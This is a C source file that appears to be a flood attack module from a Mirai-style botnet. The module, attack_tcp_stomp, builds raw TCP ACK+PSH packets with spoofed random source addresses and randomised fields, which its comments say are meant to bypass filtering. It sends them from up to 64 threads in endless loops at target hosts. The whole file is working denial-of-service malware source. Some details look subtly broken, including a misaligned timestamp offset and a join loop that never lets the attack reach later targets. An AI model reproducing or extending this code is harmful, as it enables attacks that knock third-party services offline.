#define _GNU_SOURCE

#ifdef DEBUG
#include <stdio.h>
#endif
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <linux/ip.h>
#include <linux/tcp.h>
#include <string.h>
#include <errno.h>
#include <pthread.h>

#include "includes.h"
#include "attack.h"
#include "checksum.h"
#include "rand.h"
#include "protocol.h"

#define STOMP_MAX_THREADS 64

struct stomp_thread_data {
    int fd;
    struct sockaddr_in target;
    char *pkt;
    int pkt_len;
};

static void *stomp_send_thread(void *arg)
{
    struct stomp_thread_data *data = (struct stomp_thread_data *)arg;

    while (TRUE)
    {
        char pkt_copy[512];
        memcpy(pkt_copy, data->pkt, data->pkt_len);

        struct iphdr *iph = (struct iphdr *)pkt_copy;
        struct tcphdr *tcph = (struct tcphdr *)(iph + 1);

        /* Randomize fields for bypass */
        iph->id = rand_next() & 0xffff;
        iph->saddr = rand_next();

        /* TCP options: randomize timestamps */
        uint8_t *opts = (uint8_t *)(tcph + 1);
        uint32_t *tsval = (uint32_t *)(opts + 10);
        *tsval = rand_next();

        /* Recalculate checksums */
        iph->check = 0;
        iph->check = checksum_generic((uint16_t *)iph, sizeof(struct iphdr));

        tcph->check = 0;
        tcph->check = checksum_tcpudp(iph, tcph, htons(sizeof(struct tcphdr) + 40), sizeof(struct tcphdr) + 40);

        sendto(data->fd, pkt_copy, data->pkt_len, MSG_NOSIGNAL,
               (struct sockaddr *)&data->target, sizeof(struct sockaddr_in));
    }

    return NULL;
}

void attack_tcp_stomp(uint8_t targs_len, struct attack_target *targs, uint8_t opts_len, struct attack_option *opts)
{
    int i, fd;
    uint8_t ip_tos = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_TOS, 0);
    uint16_t ip_ident = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_IDENT, 0xffff);
    uint8_t ip_ttl = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_TTL, 64);
    port_t sport = attack_get_opt_int(opts_len, opts, ATK_OPT_SPORT, 0xffff);
    port_t dport = attack_get_opt_int(opts_len, opts, ATK_OPT_DPORT, 80);
    uint32_t seq = attack_get_opt_int(opts_len, opts, ATK_OPT_SEQRND, 0xffff);
    uint32_t ack = attack_get_opt_int(opts_len, opts, ATK_OPT_ACKRND, 0xffff);
    uint32_t source_ip = attack_get_opt_ip(opts_len, opts, ATK_OPT_SOURCE, LOCAL_ADDR);
    int num_threads = attack_get_opt_int(opts_len, opts, ATK_OPT_THREADS, STOMP_MAX_THREADS);

    if (num_threads > STOMP_MAX_THREADS) num_threads = STOMP_MAX_THREADS;
    if (num_threads <= 0) num_threads = 1;

    if ((fd = socket(AF_INET, SOCK_RAW, IPPROTO_TCP)) == -1)
    {
#ifdef DEBUG
        printf("[stomp] Failed to create raw socket\n");
#endif
        while (1) sleep(1);
        return;
    }

    i = 1;
    if (setsockopt(fd, IPPROTO_IP, IP_HDRINCL, &i, sizeof(int)) == -1)
    {
#ifdef DEBUG
        printf("[stomp] Failed to set IP_HDRINCL\n");
#endif
        close(fd);
        while (1) sleep(1);
        return;
    }

    for (i = 0; i < targs_len; i++)
    {
        char *pkt = calloc(512, sizeof(char));
        struct iphdr *iph = (struct iphdr *)pkt;
        struct tcphdr *tcph = (struct tcphdr *)(iph + 1);
        uint8_t *opts = (uint8_t *)(tcph + 1);

        /* IP header */
        iph->version = 4;
        iph->ihl = 5;
        iph->tos = ip_tos;
        iph->tot_len = htons(sizeof(struct iphdr) + sizeof(struct tcphdr) + 40);
        iph->id = htons(ip_ident);
        iph->ttl = ip_ttl;
        iph->protocol = IPPROTO_TCP;
        iph->saddr = source_ip;
        iph->daddr = targs[i].addr;

        /* TCP header - Stomp: ACK + high window for amplification */
        tcph->source = htons(sport);
        tcph->dest = htons(dport);
        tcph->seq = (seq == 0xffff) ? rand_next() : htonl(seq);
        tcph->ack_seq = (ack == 0xffff) ? rand_next() : htonl(ack);
        tcph->doff = 10;
        tcph->ack = TRUE;
        tcph->psh = TRUE;
        tcph->window = htons(65535);

        /* TCP options: timestamp with large value */
        *opts++ = PROTO_TCP_OPT_NOP;
        *opts++ = PROTO_TCP_OPT_NOP;
        *opts++ = PROTO_TCP_OPT_TSVAL;
        *opts++ = 10;
        *((uint32_t *)opts) = rand_next();
        opts += sizeof(uint32_t);
        *((uint32_t *)opts) = rand_next();
        opts += sizeof(uint32_t);

        /* SACK permitted */
        *opts++ = PROTO_TCP_OPT_NOP;
        *opts++ = PROTO_TCP_OPT_NOP;
        *opts++ = PROTO_TCP_OPT_SACK;
        *opts++ = 2;

        /* Calculate checksums */
        iph->check = 0;
        iph->check = checksum_generic((uint16_t *)iph, sizeof(struct iphdr));

        tcph->check = 0;
        tcph->check = checksum_tcpudp(iph, tcph, htons(sizeof(struct tcphdr) + 40), sizeof(struct tcphdr) + 40);

        /* Launch threads */
        pthread_t threads[STOMP_MAX_THREADS];
        struct stomp_thread_data thread_data;

        thread_data.fd = fd;
        thread_data.target = targs[i].sock_addr;
        thread_data.pkt = pkt;
        thread_data.pkt_len = ntohs(iph->tot_len);

        int t;
        for (t = 0; t < num_threads; t++)
        {
            pthread_create(&threads[t], NULL, stomp_send_thread, &thread_data);
        }

        for (t = 0; t < num_threads; t++)
        {
            pthread_join(threads[t], NULL);
        }

        free(pkt);
    }

    close(fd);
}
